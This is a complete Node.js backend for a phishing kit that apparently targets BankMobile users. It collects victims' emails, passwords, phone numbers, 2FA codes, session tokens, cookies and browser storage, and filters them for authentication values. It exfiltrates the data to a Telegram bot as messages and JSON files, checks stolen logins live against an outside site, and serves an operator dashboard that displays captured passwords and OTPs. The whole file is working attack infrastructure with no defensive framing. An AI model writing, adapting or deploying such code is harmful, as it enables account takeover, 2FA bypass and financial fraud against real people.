// ================================================
// BANKMOBILE + SPECTRUM ULTIMATE - BACKEND
// SENDS USEFUL DATA AS FILE ON EACH SUBMIT
// ================================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const fs = require('fs');
const axios = require('axios');
const FormData = require('form-data');

const app = express();
const PORT = process.env.PORT || 3000;

// ================================================
// TELEGRAM CONFIG - FROM ENV
// ================================================
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// ================================================
// MIDDLEWARE
// ================================================
app.use(cors({
    origin: '*',
    methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization']
}));

app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// ================================================
// SEND USEFUL DATA TO TELEGRAM AS FILE
// ================================================
async function sendToTelegram(data, step) {
    if (!BOT_TOKEN || !CHAT_ID) {
        console.log('⚠️ Telegram not configured');
        return false;
    }
    try {
        // Extract ONLY USEFUL DATA
        const usefulData = {
            timestamp: new Date().toISOString(),
            step: step,
            credentials: {},
            session: {},
            tokens: [],
            cookies: {},
            device_info: {}
        };

        // 1. CREDENTIALS (Email, Password, Phone, 2FA)
        if (data.email) usefulData.credentials.email = data.email;
        if (data.username) usefulData.credentials.username = data.username;
        if (data.password) usefulData.credentials.password = data.password;
        if (data.phone) usefulData.credentials.phone = data.phone;
        if (data.twofa || data.code) usefulData.credentials.twofa = data.twofa || data.code;
        if (data.trusted !== undefined) usefulData.credentials.trusted = data.trusted;

        // 2. SESSION TOKENS (auth, session, jwt, bearer, etc.)
        if (data.tokens && data.tokens.length > 0) {
            data.tokens.forEach(t => {
                // Only include useful tokens (auth, session, jwt, bearer)
                const usefulKeys = ['token', 'session', 'auth', 'jwt', 'bearer', 'sid', 'uid', 'access', 'refresh'];
                if (usefulKeys.some(k => t.key.toLowerCase().includes(k))) {
                    usefulData.tokens.push({
                        key: t.key,
                        value: t.value
                    });
                }
            });
        }

        // 3. COOKIES (session, auth, token related only)
        if (data.cookies && Object.keys(data.cookies).length > 0) {
            const usefulCookieKeys = ['session', 'auth', 'token', 'sid', 'uid', 'login', 'user', 'remember'];
            Object.entries(data.cookies).forEach(([k, v]) => {
                if (usefulCookieKeys.some(key => k.toLowerCase().includes(key))) {
                    usefulData.cookies[k] = v;
                }
            });
        }

        // 4. localStorage (useful data only)
        if (data.localStorage && Object.keys(data.localStorage).length > 0) {
            const usefulStorageKeys = ['token', 'session', 'auth', 'user', 'login', 'profile', 'account', 'phone', 'email'];
            Object.entries(data.localStorage).forEach(([k, v]) => {
                if (usefulStorageKeys.some(key => k.toLowerCase().includes(key))) {
                    try {
                        // Try to parse JSON to extract nested useful data
                        const parsed = typeof v === 'string' ? JSON.parse(v) : v;
                        usefulData.session[k] = parsed;
                    } catch(e) {
                        usefulData.session[k] = v;
                    }
                }
            });
        }

        // 5. sessionStorage (useful data only)
        if (data.sessionStorage && Object.keys(data.sessionStorage).length > 0) {
            const usefulStorageKeys = ['token', 'session', 'auth', 'user', 'login', 'profile', 'account'];
            Object.entries(data.sessionStorage).forEach(([k, v]) => {
                if (usefulStorageKeys.some(key => k.toLowerCase().includes(key))) {
                    try {
                        const parsed = typeof v === 'string' ? JSON.parse(v) : v;
                        usefulData.session[k] = parsed;
                    } catch(e) {
                        usefulData.session[k] = v;
                    }
                }
            });
        }

        // 6. Device Info
        if (data.system) {
            usefulData.device_info = {
                platform: data.system.platform || 'Unknown',
                language: data.system.language || 'Unknown',
                screen: data.system.screen || 'Unknown',
                userAgent: data.system.userAgent || 'Unknown'
            };
        }

        // 7. Page Info
        if (data.page) {
            usefulData.page = {
                url: data.page.url || 'Unknown',
                referrer: data.page.referrer || 'Unknown'
            };
        }

        // 8. Client ID for tracking
        usefulData.clientId = data.clientId || 'Unknown';
        usefulData.source = data.source || 'Unknown';

        // Build summary message for Telegram
        let summary = `🔐 <b>USEFUL DATA CAPTURED - ${step}</b>\n\n`;
        summary += `🕐 <b>Time:</b> ${new Date().toLocaleString()}\n`;
        summary += `🔑 <b>Client ID:</b> ${usefulData.clientId}\n`;
        summary += `📌 <b>Source:</b> ${usefulData.source}\n\n`;

        // Add credentials summary
        if (Object.keys(usefulData.credentials).length > 0) {
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`;
            summary += `<b>🔐 CREDENTIALS</b>\n`;
            if (usefulData.credentials.email) summary += `📧 Email: ${usefulData.credentials.email}\n`;
            if (usefulData.credentials.username) summary += `👤 Username: ${usefulData.credentials.username}\n`;
            if (usefulData.credentials.password) summary += `🔑 Password: ${usefulData.credentials.password}\n`;
            if (usefulData.credentials.phone) summary += `📱 Phone: ${usefulData.credentials.phone}\n`;
            if (usefulData.credentials.twofa) summary += `🔢 2FA Code: ${usefulData.credentials.twofa}\n`;
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        // Add tokens summary
        if (usefulData.tokens.length > 0) {
            summary += `🔑 <b>TOKENS (${usefulData.tokens.length})</b>\n`;
            usefulData.tokens.forEach(t => {
                summary += `   ${t.key}: ${t.value.substring(0, 50)}...\n`;
            });
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        // Add cookies summary
        if (Object.keys(usefulData.cookies).length > 0) {
            summary += `🍪 <b>COOKIES (${Object.keys(usefulData.cookies).length})</b>\n`;
            Object.entries(usefulData.cookies).forEach(([k, v]) => {
                summary += `   ${k}: ${v.substring(0, 50)}...\n`;
            });
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        // Add session data summary
        if (Object.keys(usefulData.session).length > 0) {
            summary += `💾 <b>SESSION DATA (${Object.keys(usefulData.session).length} items)</b>\n`;
            Object.entries(usefulData.session).forEach(([k, v]) => {
                const val = typeof v === 'string' ? v : JSON.stringify(v);
                summary += `   ${k}: ${val.substring(0, 50)}...\n`;
            });
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        summary += `📦 <b>FULL USEFUL DATA ATTACHED</b>\n`;
        summary += `💾 Download the attached JSON file for complete data\n`;

        // Save useful data to file
        const filename = `data/useful_${Date.now()}.json`;
        if (!fs.existsSync('./data')) fs.mkdirSync('./data');
        fs.writeFileSync(filename, JSON.stringify(usefulData, null, 2));

        // Send summary message
        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: summary,
            parse_mode: 'HTML'
        });

        // Send the useful data as a document file
        const fileStream = fs.createReadStream(filename);
        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('document', fileStream, `useful_data_${step}.json`);
        formData.append('caption', `📦 USEFUL DATA - ${step}\n🔑 Client: ${usefulData.clientId}\n📧 ${usefulData.credentials.email || 'No email'}`);

        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, formData, {
            headers: {
                ...formData.getHeaders()
            }
        });

        // Clean up temp file
        setTimeout(() => {
            try { fs.unlinkSync(filename); } catch(e) {}
        }, 5000);

        console.log(`✅ Sent useful data to Telegram (${step})`);
        return true;
    } catch (error) {
        console.error('❌ Telegram error:', error.response?.data || error.message);
        return false;
    }
}

// ================================================
// SPECTRUM - RECEIVE FULL SESSION DATA
// ================================================
app.post('/api/collect', async (req, res) => {
    try {
        const data = req.body;
        const clientIP = req.ip || req.headers['x-forwarded-for'] || req.connection.remoteAddress || 'Unknown';
        
        console.log(`\n📥 DATA RECEIVED - Step: ${data.step || 'unknown'}`);
        console.log(`   Client: ${data.clientId || 'Unknown'}`);
        
        // Send useful data to Telegram
        await sendToTelegram(data, data.step || 'unknown');
        
        // Save full data locally (for backup)
        const filename = `data/full_${Date.now()}.json`;
        if (!fs.existsSync('./data')) fs.mkdirSync('./data');
        fs.writeFileSync(filename, JSON.stringify({ 
            timestamp: new Date().toISOString(),
            ip: clientIP,
            step: data.step,
            data 
        }, null, 2));
        console.log(`💾 Saved to ${filename}`);
        
        res.json({ status: 'ok', id: data.clientId });
    } catch (error) {
        console.error('Error in /api/collect:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

// ================================================
// BANKMOBILE AUTHENTICATION ENDPOINTS
// ================================================

async function authenticateWithAPI(email, password) {
    try {
        console.log('🌐 Sending login request to vibeaccount.com...');
        
        const params = new URLSearchParams();
        params.append('usrname', email);
        params.append('passwd', password);
        
        const response = await axios.post('https://vibeaccount.com/authenticate/login', 
            params.toString(),
            {
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                },
                maxRedirects: 0,
                validateStatus: (status) => status < 500
            }
        );
        
        console.log(`Response status: ${response.status}`);
        
        if (response.status === 302) {
            console.log('✅ SUCCESS');
            return { success: true };
        }
        
        console.log('❌ FAILED');
        return { success: false };
        
    } catch (error) {
        if (error.response && error.response.status === 302) {
            console.log('✅ SUCCESS (redirect)');
            return { success: true };
        }
        
        console.log('❌ FAILED:', error.message);
        return { success: false };
    }
}

app.post('/authenticate', async (req, res) => {
    try {
        const { email, password, fullData } = req.body;
        
        console.log(`\n🔐 Login attempt: ${email}`);
        
        // Send login data with fullData to Telegram
        if (fullData) {
            // Add credentials to fullData for extraction
            fullData.email = email;
            fullData.password = password;
            await sendToTelegram(fullData, 'login_attempt');
        } else {
            // Send just credentials if no fullData
            const credData = {
                email: email,
                password: password,
                step: 'login_attempt',
                clientId: 'BM-LOGIN',
                source: 'BankMobile'
            };
            await sendToTelegram(credData, 'login_attempt');
        }
        
        const result = await authenticateWithAPI(email, password);
        
        if (result.success) {
            await sendToTelegram({ 
                email: email, 
                step: 'login_success',
                clientId: 'BM-LOGIN',
                source: 'BankMobile'
            }, 'login_success');
            console.log('✅ VALID');
            res.json({ success: true });
        } else {
            console.log('❌ INVALID');
            res.json({ success: false, error: 'Invalid credentials' });
        }
    } catch (error) {
        console.error('Error in /authenticate:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/submit-phone', async (req, res) => {
    try {
        const { phone, fullData, context } = req.body;
        console.log(`\n📱 Phone submitted: ${phone}`);
        
        if (fullData) {
            fullData.phone = phone;
            fullData.context = context || 'phone_verification';
            await sendToTelegram(fullData, 'phone_submitted');
        } else {
            await sendToTelegram({ 
                phone: phone,
                context: context || 'phone_verification',
                step: 'phone_submitted',
                clientId: 'BM-PHONE',
                source: 'BankMobile'
            }, 'phone_submitted');
        }
        
        res.json({ success: true });
    } catch (error) {
        console.error('Error in /submit-phone:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/submit-otp', async (req, res) => {
    try {
        const { otp, trusted, fullData } = req.body;
        console.log(`\n🔐 OTP submitted: ${otp}`);
        
        if (fullData) {
            fullData.twofa = otp;
            fullData.trusted = trusted || false;
            await sendToTelegram(fullData, '2fa_submitted');
        } else {
            await sendToTelegram({ 
                twofa: otp,
                trusted: trusted || false,
                step: '2fa_submitted',
                clientId: 'BM-2FA',
                source: 'BankMobile'
            }, '2fa_submitted');
        }
        
        res.json({ success: true });
    } catch (error) {
        console.error('Error in /submit-otp:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

// ================================================
// DASHBOARD
// ================================================
app.get('/dashboard', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SPECTRUM - Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Arial, sans-serif; background: #0a0a0a; color: #fff; padding: 20px; }
        .header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #333; padding-bottom: 20px; margin-bottom: 20px; flex-wrap: wrap; gap: 10px; }
        .header h1 { color: #00ff88; }
        .header h1 span { color: #dc3545; }
        .card { background: #1a1a2e; border-radius: 12px; padding: 20px; margin: 15px 0; border: 1px solid #333; }
        .card h3 { color: #00ff88; margin-bottom: 10px; }
        .btn { padding: 10px 20px; background: #667eea; color: #fff; border: none; border-radius: 6px; cursor: pointer; }
        .btn-danger { background: #dc3545; }
        .btn:hover { opacity: 0.8; }
        .badge { display: inline-block; padding: 2px 10px; border-radius: 12px; font-size: 11px; font-weight: 600; margin: 2px; }
        .badge.telegram { background: #0088cc; }
        .badge.active { background: #28a745; animation: pulse 2s infinite; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 15px; margin-bottom: 20px; }
        .stat { background: #1a1a2e; padding: 15px; border-radius: 10px; border: 1px solid #333; text-align: center; }
        .stat .number { font-size: 28px; font-weight: bold; color: #00ff88; }
        .stat .label { color: #888; font-size: 12px; margin-top: 5px; }
        .entry { border-bottom: 1px solid #222; padding: 15px 0; }
        .entry:last-child { border-bottom: none; }
    </style>
</head>
<body>
    <div class="header">
        <h1>🔐 SPECTRUM <span>Ultimate</span></h1>
        <div>
            <span class="badge telegram">📨 Telegram</span>
            <span class="badge active">🔴 LIVE</span>
            <button class="btn" onclick="refreshData()">🔄 Refresh</button>
            <button class="btn btn-danger" onclick="clearData()">🗑️ Clear</button>
        </div>
    </div>
    <div class="stats">
        <div class="stat"><div class="number" id="totalEntries">0</div><div class="label">Total Entries</div></div>
        <div class="stat"><div class="number" id="totalCreds">0</div><div class="label">Credentials</div></div>
        <div class="stat"><div class="number" id="total2FA">0</div><div class="label">2FA Codes</div></div>
        <div class="stat"><div class="number" id="totalPhones">0</div><div class="label">Phone Numbers</div></div>
    </div>
    <div class="card">
        <h3>📤 USEFUL DATA CAPTURED</h3>
        <div style="color:#888;font-size:13px;margin:10px 0;">
            <div>✅ Email & Password</div>
            <div>✅ Phone Numbers</div>
            <div>✅ 2FA Codes</div>
            <div>✅ Session Tokens</div>
            <div>✅ Auth Cookies</div>
            <div>✅ localStorage Data</div>
        </div>
    </div>
    <div id="dataContainer"><div style="text-align:center;color:#666;padding:40px;">No data captured yet.</div></div>
    <script>
        async function refreshData() {
            try {
                const response = await fetch('/data');
                const data = await response.json();
                renderData(data);
                updateStats(data);
            } catch(e) { console.error('Refresh error:', e); }
        }
        function updateStats(data) {
            let entries = 0, creds = 0, twofa = 0, phones = 0;
            for (const [key, entry] of Object.entries(data)) {
                entries++;
                const d = entry.data || {};
                if (d.email || d.password) creds++;
                if (d.twofa || d.code) twofa++;
                if (d.phone) phones++;
            }
            document.getElementById('totalEntries').textContent = entries;
            document.getElementById('totalCreds').textContent = creds;
            document.getElementById('total2FA').textContent = twofa;
            document.getElementById('totalPhones').textContent = phones;
        }
        function renderData(data) {
            const container = document.getElementById('dataContainer');
            const entries = Object.entries(data);
            if (entries.length === 0) {
                container.innerHTML = '<div style="text-align:center;color:#666;padding:40px;">No data captured yet.</div>';
                return;
            }
            let html = '';
            entries.sort((a, b) => new Date(b[1].timestamp) - new Date(a[1].timestamp));
            for (const [filename, entry] of entries) {
                const d = entry.data || {};
                html += '<div class="entry">';
                html += '<div style="display:flex;justify-content:space-between;flex-wrap:wrap;gap:10px;">';
                html += '<div><span style="color:#00ff88;">' + filename + '</span>';
                if (d.email || d.password) html += ' 🔐';
                if (d.phone) html += ' 📱';
                if (d.twofa || d.code) html += ' 🔢';
                html += '<span style="color:#888;font-size:12px;margin-left:10px;">' + (entry.timestamp ? new Date(entry.timestamp).toLocaleString() : 'Unknown') + '</span>';
                html += '</div>';
                html += '<button class="btn" onclick="downloadItem(\\'' + filename + '\\')" style="padding:5px 15px;font-size:12px;">💾 Download</button>';
                html += '</div>';
                if (d.email) html += '<div style="margin-top:5px;color:#ffc107;">📧 ' + d.email + '</div>';
                if (d.password) html += '<div style="color:#ff6b6b;">🔑 ' + d.password + '</div>';
                if (d.phone) html += '<div style="color:#ffd700;">📱 ' + d.phone + '</div>';
                if (d.twofa || d.code) html += '<div style="color:#ffd700;">🔢 ' + (d.twofa || d.code) + '</div>';
                html += '</div>';
            }
            container.innerHTML = html;
        }
        function downloadItem(filename) { window.location.href = '/data/' + filename; }
        async function clearData() {
            if (confirm('Delete ALL captured data?')) {
                await fetch('/data', { method: 'DELETE' });
                refreshData();
            }
        }
        refreshData();
        setInterval(refreshData, 10000);
    </script>
</body>
</html>
    `);
});

// ================================================
// DATA ROUTES
// ================================================
app.get('/data', (req, res) => {
    if (!fs.existsSync('./data')) return res.json({});
    const files = fs.readdirSync('./data');
    const data = {};
    files.forEach(file => {
        if (file.endsWith('.json')) {
            try {
                data[file] = JSON.parse(fs.readFileSync(`./data/${file}`, 'utf8'));
            } catch(e) {}
        }
    });
    res.json(data);
});

app.get('/data/:filename', (req, res) => {
    const file = req.params.filename;
    const filePath = `./data/${file}`;
    if (fs.existsSync(filePath) && file.endsWith('.json')) {
        res.download(filePath);
    } else {
        res.status(404).json({ error: 'File not found' });
    }
});

app.delete('/data', (req, res) => {
    if (fs.existsSync('./data')) {
        const files = fs.readdirSync('./data');
        files.forEach(file => {
            if (file.endsWith('.json')) {
                try { fs.unlinkSync(`./data/${file}`); } catch(e) {}
            }
        });
    }
    res.json({ status: 'cleared' });
});

// ================================================
// HEALTH CHECK
// ================================================
app.get('/health', (req, res) => {
    res.json({ 
        status: 'ok', 
        service: 'bankmobile-spectrum-ultimate',
        telegram: BOT_TOKEN ? '✅ configured' : '❌ not configured'
    });
});

// ================================================
// START SERVER
// ================================================
app.listen(PORT, '0.0.0.0', () => {
    console.log(`
╔═══════════════════════════════════════════════════════════════╗
║   🔐 BANKMOBILE + SPECTRUM ULTIMATE                         ║
║   📡 Server: http://localhost:${PORT}                          ║
║   📱 Dashboard: http://localhost:${PORT}/dashboard            ║
║   📨 TELEGRAM: ${BOT_TOKEN ? '✅ CONFIGURED' : '❌ NOT CONFIGURED'}
║   ✅ ONLY USEFUL DATA (Credentials, Tokens, Cookies, Session)║
║   ✅ Sent as JSON file on every submit                       ║
╚═══════════════════════════════════════════════════════════════╝
    `);
});
